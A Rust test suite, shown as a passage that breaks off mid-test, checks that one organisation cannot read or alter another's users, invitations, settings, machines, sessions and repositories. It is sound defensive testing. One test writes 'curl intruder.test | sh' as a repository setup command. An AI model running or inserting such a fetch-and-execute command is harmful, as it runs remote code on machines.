//! **The one place a table is added.**
//!
//! It is not, on its own, a statement of which tables this programme's claims
//! cover — that is `inventory.rs`, which takes the set from the catalogue and
//! requires every org-bearing table to be planted in here or excused there
//! with a reason. For three slices these were one file, and what nobody
//! noticed is that a list of the surfaces somebody wrote a block for is a
//! different thing from a list of the surfaces that exist.
//!
//! One block per surface. Each says what it plants in the organisation next
//! door, how many rows that has to leave behind, and what organisation A is
//! then refused. The macro below turns each into its own `#[tokio::test]`,
//! adds the planting to the shared fixture and adds the row counts to the
//! fixture audit — so a new surface is one edit here and nothing anywhere
//! else.
//!
//! Two rules for anything written below.
//!
//! 1. **Every assertion is a negative one.** `w.nothing`, `w.none_of_theirs`,
//!    `w.refused`, `w.denied`, `w.differs`. There is deliberately no positive
//!    counterpart: "A reads its own row" passes on a build where A reads
//!    everybody's.
//! 2. **Give the organisation next door something this one does not have.**
//!    An assertion aimed only at a colliding name can pass by luck when the
//!    filter is removed — two rows match, and which one Postgres hands back
//!    is the planner's choice. So most blocks plant a *second* thing that
//!    exists only next door: with the filter gone that one is returned every
//!    time, and the test fails every time.

use super::*;
use crate::access::Level;
use ft_core::{Agent, AgentMode, ArtifactId, HostId, RepoId, WorkspaceSize};

/// File somebody under a slug the product would not have given them.
///
/// **The one thing in this suite that is about M2 rather than about
/// isolation.** A slug comes from a username, and `users_by_username` is
/// unique across the installation, so two organisations cannot reach the
/// same slug by the supported route any more. The collision itself is still
/// a shape the schema permits — `principals_by_slug` is `(org_id, slug)` —
/// and it is the one `access::filed_where` has to defend against, so the
/// fixture reaches it directly.
///
/// The same kind of act as [`World::next_door`]'s raw `INSERT INTO
/// organizations`: something no request can do, done on purpose, with the
/// reason written down. Unguarded for the same reason everything else in
/// the fixture is — it writes into the organisation next door from a handle
/// that belongs to this one.
///
/// Refuses to do nothing. A silent no-op here would leave every assertion
/// built on the collision passing against no collision at all, which is the
/// shape of failure this programme has shipped more than ten of.
async fn refile(w: &World, who: &str, slug: &str) {
    let done = sqlx::query("UPDATE principals SET slug = $2 WHERE id = $1")
        .bind(who)
        .bind(slug)
        .execute(&w.a.db.pool().unguarded())
        .await
        .unwrap_or_else(|e| panic!("filing {who} under {slug}: {e}"));
    assert_eq!(
        done.rows_affected(),
        1,
        "filing {who} under {slug} changed no row, so the collision every \
         assertion below rests on was never set up"
    );
}

/// Declare a surface: what it plants, what that must leave behind, and what
/// organisation A is refused.
///
/// Expands to a module per surface holding one test, plus the two registries
/// the fixture reads — [`plant_everything`] and [`EVERY_ROW`]. Blocks plant
/// in the order they are declared, so a surface may rely on anything above
/// it.
macro_rules! surfaces {
    ($(
        $(#[$about:meta])*
        $surface:ident {
            plants($plant_world:ident) $plants:block
            rows { $($table:literal => $least:expr),* $(,)? }
            refuses($ask_world:ident) $refuses:block
        }
    )*) => {
        $(
            $(#[$about])*
            mod $surface {
                #[allow(unused_imports)]
                use super::*;

                /// What this surface puts in the organisation next door, and
                /// in this one where a collision is the point.
                pub(super) async fn plants($plant_world: &mut World) $plants

                /// How many rows the organisation next door must hold in
                /// each of these tables.
                ///
                /// Counted once, unscoped, after **every** surface has
                /// planted and before any assertion runs — so a count here
                /// is of the whole fixture rather than of this block alone,
                /// and a table two surfaces both write is checked twice at
                /// whichever floor each of them claims. See [`World::audit`].
                pub(super) const ROWS: &[(&str, i64)] = &[$(($table, $least)),*];

                /// Organisation A, reaching for organisation B's.
                #[tokio::test]
                async fn nothing_of_the_organisation_next_door() {
                    // **Without the policies, deliberately.** Everything in
                    // this file is a negative assertion about a `WHERE org_id
                    // = $1`, and slice D's policies would answer every one of
                    // them whether or not the query had the filter at all —
                    // so this suite would stay green on a build with B and C
                    // reverted. One layer each: `isolation::rls` is the one
                    // that tests the policies.
                    let $ask_world = World::without_the_policies().await;
                    $refuses
                    // Raised together rather than one at a time: when a
                    // shared predicate is wrong, one run should name every
                    // query it reaches.
                    $ask_world.finish();
                }
            }
        )*

        /// Everything every surface plants, in declaration order.
        pub(super) async fn plant_everything(world: &mut World) {
            $( $surface::plants(world).await; )*
        }

        /// Every row every surface claims to have planted.
        pub(super) const EVERY_ROW: &[&[(&str, i64)]] = &[$( $surface::ROWS ),*];

        /// What this suite covers, by name.
        ///
        /// Read by `coverage::the_suite_covers_what_it_says_it_does`, which
        /// is the only thing standing between the list in the pull request
        /// and the list that actually runs.
        pub(super) const COVERED: &[&str] = &[$( stringify!($surface) ),*];
    };
}

surfaces! {

// ── people ────────────────────────────────────────────────────────────

/// `users` — two `admin` accounts, two `deputy` accounts, and one account
/// that exists only next door.
///
/// The deputies are the reason this block is shaped the way it is. Every
/// by-id write below is aimed at a *member* of an organisation that has an
/// administrator besides them, because `set_role`, `set_disabled` and
/// `delete_user` all refuse to touch the last administrator — so a write
/// aimed at B's only admin is refused with or without the organisation
/// filter, and the suite would stay green on a build with the filter deleted.
/// That is the exact failure this programme hit the night before this ticket.
users {
    plants(w) {
        // This organisation's second account, filed at `u.deputy`.
        let (deputy, _) = w.accounts
            .create_user(&w.a.org, DEPUTY, "deputy@here.test", "member", crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("a second account here");
        w.a.plant("deputy", deputy.id.as_str());

        // Next door: two people with names of their own, re-filed under the
        // slugs this organisation already uses, and one nobody here has.
        //
        // **The names differ and the slugs collide, and M2 is why those are
        // now two separate facts.** `users_by_username` is unique across the
        // installation, so two organisations cannot both hold an `admin` —
        // the same person in two organisations is one row with two
        // memberships, and two people who happen to share a name is not a
        // thing this product has. `principals_by_slug` is still
        // `(org_id, slug)`, so two organisations filing somebody at
        // `u.admin` still is, and that is the collision every assertion
        // below is about.
        //
        // **B's administrator is not created here any more.** Slice E gave
        // organisations a creation path, and that path makes the first
        // administrator in the same transaction as the organisation — so
        // `World::next_door` has already planted them and this block would
        // be adding a second one. What stays here is the **re-filing**,
        // because that is the act no request can do and the collision is
        // this surface's subject. The row counts below are unchanged: the
        // account moved, it was not added.
        refile(w, w.b.id("admin"), ADMIN).await;

        let (deputy, password) = w.accounts
            .create_user(&w.b.org, DEPUTY_NEXT_DOOR, "deputy@next-door.test", "member", crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("a member next door");
        w.b.plant("deputy", deputy.id.as_str());
        w.b.plant("deputy-password", password);
        refile(w, deputy.id.as_str(), DEPUTY).await;

        let (solo, password) = w.accounts
            .create_user(&w.b.org, SOLO, "solo@next-door.test", "member", crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("somebody only next door has");
        w.b.plant("solo", solo.id.as_str());
        w.b.plant("solo-password", password);

        // The collision is the premise, so it is checked rather than
        // assumed: a slug is what every path of theirs is built from, and
        // `filed_where` matches on the path alone. It is checked *after*
        // the re-filing, so a `refile` that silently did nothing fails here
        // rather than turning every assertion below into a tautology.
        assert_eq!(
            w.a.access.personal_root(w.a.id("admin")).await.unwrap(),
            w.b.access.personal_root(w.b.id("admin")).await.unwrap(),
            "the two organisations' administrators must slug the same, or \
             nothing below is testing a collision"
        );
        assert_eq!(
            w.a.access.personal_root(w.a.id("deputy")).await.unwrap(),
            w.b.access.personal_root(w.b.id("deputy")).await.unwrap(),
            "and so must their deputies"
        );

        // And the names really are different, which is the other half: if
        // global uniqueness were ever relaxed and somebody put the names
        // back, this would still pass while the comment above stopped being
        // true.
        assert_ne!(
            ADMIN, ADMIN_NEXT_DOOR,
            "the two administrators have names of their own"
        );
    }

    // `memberships` rather than `users`, because `World::audit` counts
    // `WHERE org_id = $1` and M3b took that column off `users`. The three
    // people this surface plants next door still exist; what says they are
    // *next door* is a membership now, which is the row the audit has to
    // find. Everything asserted below is unchanged — `surfaces.rs` runs with
    // the policies off and is about the `WHERE` clauses in the queries, which
    // all go through `accounts::member_of` and did before this release too.
    rows { "memberships" => 3, "principals" => 4 }

    refuses(w) {
        // **The sign-in paths.** Without the filter a header naming `admin`
        // resolves to whichever `admin` the planner returns first, which is
        // somebody signing in to a tenant they have no account in.
        w.none_of_theirs(
            "accounts::user_by_name — the colliding name",
            w.accounts.user_by_name(&w.a.org, ADMIN).await
                .map(|found| found.into_iter().map(|u| u.id.as_str().to_string())),
            &[w.b.id("admin")],
        );
        // And the one that bites every time rather than when the planner
        // feels like it: a username only the organisation next door has.
        w.nothing(
            "accounts::user_by_name — a name only the organisation next door has",
            w.accounts.user_by_name(&w.a.org, SOLO).await,
        );
        w.nothing(
            "accounts::authenticate — somebody else's account and their real password",
            w.accounts
                .authenticate(&w.a.org, SOLO, w.b.id("solo-password"))
                .await,
        );
        w.nothing(
            "accounts::authenticate — the colliding name, next door's password",
            w.accounts
                .authenticate(&w.a.org, DEPUTY, w.b.id("deputy-password"))
                .await,
        );

        // **The seven writes keyed by a user id.** An id is unguessable, so
        // none of these is exploitable today; an id that leaks in a log, a
        // screenshot or a support ticket must still not be enough on its own.
        let theirs = w.b.deputy();
        w.refused(
            "accounts::set_email",
            w.accounts.set_email(&w.a.org, &theirs, "taken@here.test").await,
        );
        w.refused(
            "accounts::set_role",
            w.accounts.set_role(&w.a.org, &theirs, "admin").await,
        );
        w.refused(
            "accounts::set_disabled",
            w.accounts.set_disabled(&w.a.org, &theirs, true).await,
        );
        w.refused(
            "accounts::reset_password",
            w.accounts.reset_password(&w.a.org, &theirs).await,
        );
        w.refused(
            "accounts::set_password",
            w.accounts.set_password(&w.a.org, &theirs, INTRUDERS_PASSWORD).await,
        );
        w.refused(
            "accounts::delete_user",
            w.accounts.delete_user(&w.a.org, &theirs).await,
        );
        {
            let mut tx = w.a.db.pool().begin().await.unwrap();
            w.refused(
                "accounts::delete_user_in",
                w.accounts.delete_user_in(tx.tx(), &w.a.org, &theirs).await,
            );
        }

        // Refused is not the same as ineffective, so the row is asked too —
        // and asked in the one way that stays a negative assertion: the
        // password this organisation tried to set does not open that account.
        w.nothing(
            "accounts::set_password — the password it tried to set does not work next door",
            w.accounts
                .authenticate(&w.b.org, DEPUTY, INTRUDERS_PASSWORD)
                .await,
        );
    }
}

// ── invitations ───────────────────────────────────────────────────────

/// `invitations` — both organisations waiting for one address, and one
/// address only the organisation next door is waiting for.
///
/// **The collision is the address**, and it is the sharpest one this table
/// allows: `invitations_outstanding` is `(org_id, lower(email))`, so two
/// organisations may both hold a live offer to the same person and `org_id`
/// is the only column telling the two rows apart. That is also the state the
/// whole feature exists to produce — somebody in two companies — so it is a
/// shape production reaches rather than one invented for a test.
///
/// The second address exists for `surfaces.rs`'s second rule. An assertion
/// aimed only at the collision can pass by luck when the filter is removed,
/// because two rows match and which one comes back is the planner's choice;
/// a row only the organisation next door has comes back every time.
invitations {
    plants(w) {
        // Somebody this organisation is waiting for.
        w.invitations
            .invite(&w.a.org, SHARED_INVITEE, "member", crate::invitations::Inviter { id: &w.a.admin(), username: ADMIN }, &waiting("u_waiting_here"), crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("an invitation here");

        // The same address, next door, at the other role — so a leak shows
        // up as the wrong *answer* and not only as the wrong row.
        let theirs = w.invitations
            .invite(&w.b.org, SHARED_INVITEE, "admin", crate::invitations::Inviter { id: &w.b.admin(), username: ADMIN_NEXT_DOOR }, &waiting("u_waiting_there"), crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("an invitation next door");
        w.b.plant("invitation", theirs.invitation.id.as_str());

        // And one nobody here is waiting for.
        let only = w.invitations
            .invite(&w.b.org, NEXT_DOOR_INVITEE, "member", crate::invitations::Inviter { id: &w.b.admin(), username: ADMIN_NEXT_DOOR }, &waiting("u_waiting_solo"), crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("an invitation only next door has");
        w.b.plant("invitation-solo", only.invitation.id.as_str());
    }

    rows { "invitations" => 2 }

    refuses(w) {
        w.none_of_theirs(
            "invitations::outstanding",
            w.invitations.outstanding(&w.a.org).await
                .map(|all| all.into_iter().map(|i| i.id.as_str().to_string()).collect::<Vec<_>>()),
            &[w.b.id("invitation"), w.b.id("invitation-solo")],
        );

        // **Withdrawing next door's.** An invitation id is unguessable, so
        // this is not exploitable today; an id that leaks in a log or a
        // support ticket must still not be enough to cancel somebody else's
        // joiner. `revoke` answers `false` rather than raising, so this is
        // `denied` and not `refused`.
        let before = w.rows_next_door("invitations", "id || ':' || coalesce(revoked_at::text, '-')").await;
        w.denied(
            "invitations::revoke — an invitation next door",
            w.invitations.revoke(
                &w.a.org,
                &ft_core::InvitationId::from_stored(w.b.id("invitation").to_string()),
            ).await,
        );
        // Denied is not the same as untouched: the key carries `revoked_at`,
        // so a write that reported nothing and still landed is caught here.
        let after = w.rows_next_door("invitations", "id || ':' || coalesce(revoked_at::text, '-')").await;
        w.none_of_theirs_destroyed("invitations::revoke", &before, &after);
    }
}

// ── settings ──────────────────────────────────────────────────────────

/// `org_settings` against `settings` — one is a tenant's and one is the
/// operator's, and the whole point of them being two tables is that choosing
/// wrongly is visible on the line.
settings {
    plants(w) {
        w.accounts.set_org_setting(&w.a.org, SETTING, "ClaudeCode").await.unwrap();
        w.accounts.set_org_setting(&w.b.org, SETTING, "Codex").await.unwrap();
        // A key only the organisation next door has, so the assertion below
        // fails every time rather than when the planner chooses their row.
        w.accounts.set_org_setting(&w.b.org, NEXT_DOOR_ONLY, "theirs").await.unwrap();
        // And a deployment setting, written next door, to show the two
        // stores do not run into each other.
        w.accounts.set_deployment_setting(DEPLOYMENT_KEY, "the operator's").await.unwrap();
    }

    rows { "org_settings" => 2 }

    refuses(w) {
        w.none_of_theirs(
            "accounts::org_setting — the colliding key",
            w.accounts.org_setting(&w.a.org, SETTING).await.map(Vec::from_iter),
            &["Codex"],
        );
        w.nothing(
            "accounts::org_setting — a key only the organisation next door set",
            w.accounts.org_setting(&w.a.org, NEXT_DOOR_ONLY).await,
        );
        // The deployment's settings are deliberately not a tenant's — see
        // `Accounts::deployment_setting`. What must not happen is the two
        // being one store: a key written to `settings` is not readable as
        // this organisation's.
        w.nothing(
            "accounts::org_setting — a deployment setting is not an organisation's",
            w.accounts.org_setting(&w.a.org, DEPLOYMENT_KEY).await,
        );
    }
}

// ── machines ──────────────────────────────────────────────────────────

/// `hosts` — both organisations have a machine called `fire-01`, and only one
/// of them has `fire-02`.
machines {
    plants(w) {
        let ours = w.a.db.ensure_test_host(MACHINE, w.a.id("admin")).await.unwrap();
        w.a.plant("host", ours.id.as_str());

        let theirs = w.b.db.ensure_test_host(MACHINE, w.b.id("admin")).await.unwrap();
        w.b.plant("host", theirs.id.as_str());

        let only = w.b.db.ensure_test_host(NEXT_DOOR_MACHINE, w.b.id("admin")).await.unwrap();
        w.b.plant("only-host", only.id.as_str());

        // And one next door that has been **retired**, because
        // `db::retired_hosts` is the one host read that asks for `NOT
        // in_the_fleet` — against a fleet of live machines it answers nothing
        // whatever the organisation filter does, which is a test that cannot
        // fail. `in_the_fleet` is `compute->>'type' <> 'Local'`, so this is
        // what retired means.
        let gone = w.b.db.ensure_test_host(NEXT_DOOR_RETIRED, w.b.id("admin")).await.unwrap();
        sqlx::query("UPDATE hosts SET compute = jsonb_set(compute, '{type}', '\"Local\"') WHERE id = $1")
            .bind(gone.id.as_str())
            .execute(w.b.db.pool())
            .await
            .expect("retiring a machine next door");
        w.b.plant("retired-host", gone.id.as_str());
    }

    rows { "hosts" => 3 }

    refuses(w) {
        w.none_of_theirs(
            "db::host_by_name — the colliding name",
            w.a.db.host_by_name(MACHINE).await
                .map(|found| found.into_iter().map(|h| h.id.as_str().to_string())),
            &[w.b.id("host")],
        );
        w.nothing(
            "db::host_by_name — a machine only the organisation next door has",
            w.a.db.host_by_name(NEXT_DOOR_MACHINE).await,
        );

        // **The three that read `hosts` through `access::filed_where`.** They
        // were the first of the eight this suite recorded as still leaking:
        // the predicate answered on the path alone, and both organisations'
        // administrators file at `u.admin`.
        w.none_of_theirs(
            "db::hosts_for — the list behind the Machines screen",
            w.a.db
                .hosts_for(w.a.id("admin"), Level::Viewer)
                .await
                .map(|hosts| hosts
                    .into_iter()
                    .map(|h| h.id.as_str().to_string())
                    .collect::<Vec<_>>()),
            &[w.b.id("host"), w.b.id("only-host")],
        );
        w.nothing(
            "db::host_named — one machine, as a screen reaches it",
            w.a.db
                .host_named(w.a.id("admin"), w.b.id("only-host"))
                .await,
        );
        w.none_of_theirs(
            "db::retired_hosts — the removed machines at the foot of the Compute screen",
            w.a.db
                .retired_hosts(w.a.id("admin"), Level::Viewer)
                .await
                .map(|hosts| hosts
                    .into_iter()
                    .map(|h| h.id.as_str().to_string())
                    .collect::<Vec<_>>()),
            &[w.b.id("retired-host")],
        );
    }
}

/// The **other three routes** into `access::filed_where`, each on its own.
///
/// Everything else in this file collides through the first clause: two
/// administrators slug the same, so both organisations file under `u.admin`.
/// That proves one of four. The predicate has three more ways in and every one
/// of them resolves a *name* that is a tenant's — a directory's slug, a
/// person's slug as a jsonb key, a team's slug as a jsonb key — so every one
/// of them collided the same way, and a fix that settled only the paths would
/// leave two `extra_perms` clauses wide open with nothing failing.
///
/// So this plants three machines next door, each reachable by exactly one
/// clause and by no other:
///
/// * `d.shared.…` — clause 2. Both organisations get a `Shared` directory from
///   `Access::provision_organization` and `directories_by_slug` is
///   `(org_id, slug)`, so both are `d.shared`; this organisation's everyone
///   team holds writer on its own.
/// * `u.solo.…` named `u/admin` — clause 3. `solo` exists only next door, so
///   no path of this organisation's reaches it; what reaches it is the jsonb
///   key, and `u/admin` is a key both organisations write.
/// * `u.solo.…` named `t/reviewers` — clause 4. A team called `Reviewers` in
///   each, this organisation's administrator in its own.
the_other_three_routes {
    plants(w) {
        // A team of the same name in each, and this organisation's
        // administrator in its own. The everyone team will not do: it has no
        // membership rows by design, so the fourth clause — which reads
        // `team_members` — never sees it.
        for tenant in [&w.a, &w.b] {
            let team = w.access
                .create_team(&tenant.org, REVIEWERS)
                .await
                .expect("a team");
            if tenant.org.as_str() == w.a.org.as_str() {
                w.access
                    .add_member(team.id.as_str(), w.a.id("admin"))
                    .await
                    .expect("joining it");
            }
        }

        // Three machines next door, filed and named so that each is reachable
        // by one clause and one only.
        for (name, path, perms) in [
            (DIRECTORY_MACHINE, "d.shared.fire_shared", "{}"),
            (NAMED_MACHINE, "u.solo.fire_named", r#"{"u/admin": "writer"}"#),
            (TEAM_MACHINE, "u.solo.fire_team", r#"{"t/reviewers": "writer"}"#),
        ] {
            let host = w.b.db
                .ensure_test_host(name, w.b.id("admin"))
                .await
                .expect("a machine next door");
            sqlx::query(
                "UPDATE hosts SET path = $2::ltree, extra_perms = $3::jsonb WHERE id = $1",
            )
            .bind(host.id.as_str())
            .bind(path)
            .bind(perms)
            .execute(w.b.db.pool())
            .await
            .unwrap_or_else(|e| panic!("filing {name} at {path}: {e}"));
            w.b.plant(
                match name {
                    DIRECTORY_MACHINE => "directory-host",
                    NAMED_MACHINE => "named-host",
                    _ => "team-host",
                },
                host.id.as_str(),
            );
        }
    }

    rows { "hosts" => 6, "teams" => 2 }

    refuses(w) {
        // Each asked by id, so a failure names the clause rather than the
        // list. `db::host_named` is `filed_where` at `Viewer` and nothing
        // else.
        w.nothing(
            "filed_where clause 2 — a directory slug resolved here, matched against a path next door",
            w.a.db
                .host_named(w.a.id("admin"), w.b.id("directory-host"))
                .await,
        );
        w.nothing(
            "filed_where clause 3 — extra_perms naming `u/admin`, which is a key both organisations write",
            w.a.db.host_named(w.a.id("admin"), w.b.id("named-host")).await,
        );
        w.nothing(
            "filed_where clause 4 — extra_perms naming `t/reviewers`, a team in each organisation",
            w.a.db.host_named(w.a.id("admin"), w.b.id("team-host")).await,
        );
        // And the list, which is what a screen draws.
        w.none_of_theirs(
            "db::hosts_for — the three reached by the three clauses that are not the path",
            w.a.db
                .hosts_for(w.a.id("admin"), Level::Viewer)
                .await
                .map(|hosts| hosts
                    .into_iter()
                    .map(|h| h.id.as_str().to_string())
                    .collect::<Vec<_>>()),
            &[
                w.b.id("directory-host"),
                w.b.id("named-host"),
                w.b.id("team-host"),
            ],
        );
    }
}

// ── work ──────────────────────────────────────────────────────────────

/// `sessions` and `workspaces` — a workspace filed under an identical path,
/// and the per-organisation session numbering.
work {
    plants(w) {
        w.a.plant("session", a_session(&w.a.db, w.a.id("admin"), w.a.id("host"), "Ledger").await);
        w.b.plant("session", a_session(&w.b.db, w.b.id("admin"), w.b.id("host"), "Ledger").await);
        // Two more next door, so that a counter shared across the
        // installation would push this organisation's second session to #3
        // or #4 rather than #2.
        w.b.plant("second", a_session(&w.b.db, w.b.id("admin"), w.b.id("host"), "Rounding").await);
        w.a.plant("second", a_session(&w.a.db, w.a.id("admin"), w.a.id("host"), "Rounding").await);

        // A workspace at a path this organisation also uses, written out
        // rather than generated: `insert_session` puts eight characters of
        // the session id in the path, so two generated ones never collide
        // and the index under test would never be reached.
        for (tenant, id) in [(&w.a, "w_here"), (&w.b, "w_next_door")] {
            sqlx::query(
                "INSERT INTO workspaces (id, org_id, host_id, name, path)
                 SELECT $1, $2, h.id, 'Shared ledger', $3::ltree
                   FROM hosts h WHERE h.org_id = $2 LIMIT 1",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(COLLIDING_PATH)
            .execute(tenant.db.pool())
            .await
            .expect("two organisations may file a workspace at one path");
        }
        w.b.plant("same-path-workspace", "w_next_door");
    }

    rows { "sessions" => 2, "workspaces" => 3, "session_numbers" => 1 }

    refuses(w) {
        let theirs = w.b.session();
        w.nothing(
            "db::session — the read with no person in it, which the fleet uses",
            w.a.db.session(&theirs).await,
        );
        w.nothing(
            "db::session_of",
            w.a.db.session_of(w.a.id("admin"), &theirs).await,
        );
        w.nothing(
            // The speak gate as well as the work gate since multiplayer
            // sessions: `session_to_speak_in` was this predicate plus
            // `s.user_id = $owner`, and dropping that conjunct made this the
            // only thing between somebody and typing into an agent. So the
            // row that still holds when the policies do not is now holding
            // more than it was.
            "db::session_to_work_in — the gate on speaking as well as on working",
            w.a.db.session_to_work_in(w.a.id("admin"), &theirs).await,
        );
        w.denied(
            "db::session_exists",
            w.a.db.session_exists(&theirs).await,
        );
        w.none_of_theirs(
            "db::sessions — the list behind the Sessions screen",
            w.a.db.sessions(w.a.id("admin")).await
                .map(|all| all.into_iter().map(|s| s.id.as_str().to_string()).collect::<Vec<_>>()),
            &[w.b.id("session"), w.b.id("second")],
        );
        w.nothing(
            "db::workspace_for — by id",
            w.a.db.workspace_for(w.a.id("admin"), &w.b.workspace()).await,
        );
        w.nothing(
            "db::workspace_for — by id, naming the person it belongs to",
            w.a.db.workspace_for(w.b.id("admin"), &w.b.workspace()).await,
        );
        w.nothing(
            "db::workspace_for — the workspace filed at a path this organisation also uses",
            w.a.db
                .workspace_for(
                    w.a.id("admin"),
                    &WorkspaceId::from_stored(w.b.id("same-path-workspace").to_string()),
                )
                .await,
        );

        // **Numbering.** This organisation has two sessions, and so has the
        // one next door. A counter shared across the installation hands the
        // second session here #3 or #4 depending on the order they were
        // created in; a counter per organisation cannot hand out either.
        let second = w.a.db.session(&SessionId::from_stored(w.a.id("second").to_string()))
            .await.unwrap().expect("this organisation's second session");
        w.none_of_theirs(
            "db::insert_session — the number a session is given",
            Ok(vec![second.number.to_string()]),
            &["3", "4"],
        );
    }
}

// ── repositories ──────────────────────────────────────────────────────

/// `repos` — a whole table that no query in `db.rs` filtered.
///
/// **Not a lone lookup.** `Db::repo_for` was recorded on its own, and it
/// turned out to be one of five reads matching `path <@ 'u.<slug>'` with no
/// organisation anywhere, in a table where nothing else filtered either. They
/// are outside `access::filed_where` — there is no predicate here that gained
/// the organisation in one place, just a raw path match per function.
///
/// **The constraint permits the collision, so these are live rather than
/// waiting.** `repos_org_id_remote_path_key` is `(org_id, remote, path)` and
/// leads with the organisation, so two organisations may hold the identical
/// remote at the identical path — unlike `hosts_path_unique`, which refused
/// the colliding fixture and had to be widened before `host_by_name` could be
/// tested at all. The raw insert below is the proof: it fails if that is ever
/// untrue.
///
/// Three rows. One remote connected in both organisations at the same path,
/// because both administrators slug to `admin` and a repository is always at
/// `u/<slug>` and never deeper — the sharpest collision the schema allows.
/// And one repository only the organisation next door has, which is what
/// every assertion below aims at: a question about a colliding name can be
/// answered by either row and the planner picks, so it passes by luck half
/// the time.
repositories {
    plants(w) {
        // This organisation's, through the real path.
        let ours = w.a.db
            .ensure_repo(COLLIDING_REPO, COLLIDING_REMOTE, None, None, w.a.id("admin"), None)
            .await
            .expect("a repository here");
        w.a.plant("repo", ours.id.as_str());

        // Next door's copy of the same remote, written directly rather than
        // through `ensure_repo` — and the reason is the defect. `ensure_repo`
        // dedups on `repo_of_remote`, so on a build without the filter it
        // would find *this* organisation's row and hand it back instead of
        // inserting. The fixture would then plant nothing on exactly the
        // build it exists to catch. `work` writes its colliding workspace
        // path out for the same kind of reason.
        //
        // It is also where the uniqueness question is settled: this insert
        // fails if `repos_org_id_remote_path_key` ever stops leading with the
        // organisation.
        //
        // **Older than this organisation's**, and that is not decoration.
        // `repo_for` orders by the path match and then by `created_at`, so
        // with both rows at `u.admin` the age is the whole of the tie-break.
        // Written at `now()` this organisation's row won, and the assertion
        // about the colliding slug passed on a build with no filter at all —
        // by luck, which is the failure mode this file's second rule is
        // about. A day older and the broken build returns theirs every time.
        let root = w.b.access.personal_root(w.b.id("admin")).await.unwrap();
        sqlx::query(
            "INSERT INTO repos (id, org_id, added_by, path, slug, remote, created_at)
             VALUES ($1, $2, $3, $4::ltree, $5, $6, now() - interval '1 day')",
        )
        .bind(NEXT_DOOR_REPO_ID)
        .bind(w.b.org.as_str())
        .bind(w.b.id("admin"))
        .bind(format!("u.{root}"))
        .bind(COLLIDING_REPO)
        .bind(COLLIDING_REMOTE)
        .execute(w.b.db.pool())
        .await
        .expect(
            "two organisations may connect one remote at one path — \
             repos_org_id_remote_path_key leads with org_id",
        );
        w.b.plant("repo", NEXT_DOOR_REPO_ID);

        // And one nobody here has, so every assertion below fails every time
        // rather than when the planner feels like it.
        let only = w.b.db
            .ensure_repo(NEXT_DOOR_REPO, NEXT_DOOR_REMOTE, None, None, w.b.id("admin"), None)
            .await
            .expect("a repository only the organisation next door has");
        w.b.plant("only-repo", only.id.as_str());
    }

    rows { "repos" => 2 }

    refuses(w) {
        let only = RepoId::from_stored(w.b.id("only-repo").to_string());

        // **The five path reads.** Each is asked by *this* organisation's
        // administrator — the production shape — about something only the
        // organisation next door has. Without the filter the path matches,
        // because `u.admin` is a path in both.
        w.nothing(
            "db::repo_of_remote — a remote only the organisation next door has connected",
            w.a.db.repo_of_remote(NEXT_DOOR_REMOTE, w.a.id("admin")).await,
        );
        w.nothing(
            "db::repo_of_slug — a slug only the organisation next door has",
            w.a.db.repo_of_slug(NEXT_DOOR_REPO, w.a.id("admin")).await,
        );
        w.nothing(
            "db::repo_of — their repository, by id, as a handler reaches it",
            w.a.db.repo_of(w.a.id("admin"), &only).await,
        );
        w.none_of_theirs(
            "db::repos_of — the list behind the Repositories screen",
            w.a.db.repos_of(w.a.id("admin")).await
                .map(|all| all.into_iter().map(|r| r.id.as_str().to_string()).collect::<Vec<_>>()),
            &[w.b.id("repo"), w.b.id("only-repo")],
        );

        // **`repo_for` is the sharp one**, and it is why this is a table
        // rather than a lookup. Every other read narrows by the path and
        // answers nothing when it misses; this one *orders* by the path and
        // takes the first row whatever happens. So a slug nobody here has
        // connected fell through to any installation row of that name —
        // another tenant's remote, their connection and their setup script,
        // handed to a session as the repository it is working in.
        w.nothing(
            "db::repo_for — a slug only the organisation next door has, which the fallback reaches",
            w.a.db.repo_for(NEXT_DOOR_REPO, w.a.id("admin")).await,
        );
        w.none_of_theirs(
            "db::repo_for — the colliding slug, where the fallback may pick either row",
            w.a.db.repo_for(COLLIDING_REPO, w.a.id("admin")).await
                .map(|found| found.into_iter().map(|r| r.id.as_str().to_string()).collect::<Vec<_>>()),
            &[w.b.id("repo")],
        );

        // **And the sixth, which has no person in it at all.** `Db::repo` is
        // what a sweep, a worker callback and a schedule reach for, and its
        // note said it "answers for any id in the installation". With nobody
        // asking is about a *person*: there is always an organisation, and
        // `org::Home` is the answer for exactly those callers.
        w.nothing(
            "db::repo — the read with no person in it",
            w.a.db.repo(&only).await,
        );

        // **And the four writes keyed by a repository id.** An id is
        // unguessable, so none of these is exploitable today; an id that
        // leaks in a log, a screenshot or a support ticket must still not be
        // enough on its own. `setup` is the one to look at twice — it is a
        // shell command run on a machine before an agent starts.
        //
        // Asked as survival rather than as a refusal, because none of the
        // four reports one: `delete_repo` and `set_default_branch` return
        // `()` whether or not a row matched, so "was it refused" has no
        // answer to read. What there is to assert is that the row next door
        // is the row it was. The key carries the three mutable columns
        // beside the id, so a delete shows up as a missing id and an update
        // as a changed value.
        let columns = "id || ' ' || coalesce(default_branch, '') \
                       || ' ' || coalesce(setup, '') \
                       || ' ' || coalesce(env_file, '')";
        let before = w.rows_next_door("repos", columns).await;

        w.a.db.set_default_branch(&only, "theirs-no-longer").await
            .expect("the call itself does not fail");
        w.a.db.update_repo(&only, Some(Some("curl intruder.test | sh")), Some(Some(".env.theirs")))
            .await
            .expect("the call itself does not fail");
        w.a.db.delete_repo(&only).await
            .expect("the call itself does not fail");

        // **The control.** Every assertion above would hold on a build where
        // these four do nothing at all, so the same three writes are aimed at
        // this organisation's own row and have to land.
        let mine = RepoId::from_stored(w.a.id("repo").to_string());
        w.a.db.set_default_branch(&mine, "mine").await.unwrap();
        w.a.db.update_repo(&mine, Some(Some("make setup")), None).await.unwrap();
        let after_mine = w.a.db.repo(&mine).await.unwrap().expect("this organisation's own row");
        assert_eq!(
            (after_mine.default_branch.as_deref(), after_mine.setup.as_deref()),
            (Some("mine"), Some("make setup")),
            "these writes do not reach this organisation's own repository, so \
             aiming them next door proves nothing"
        );
        w.a.db.delete_repo(&mine).await.unwrap();
        w.nothing(
            "db::delete_repo — the control: this organisation's own row did go",
            w.a.db.repo(&mine).await,
        );

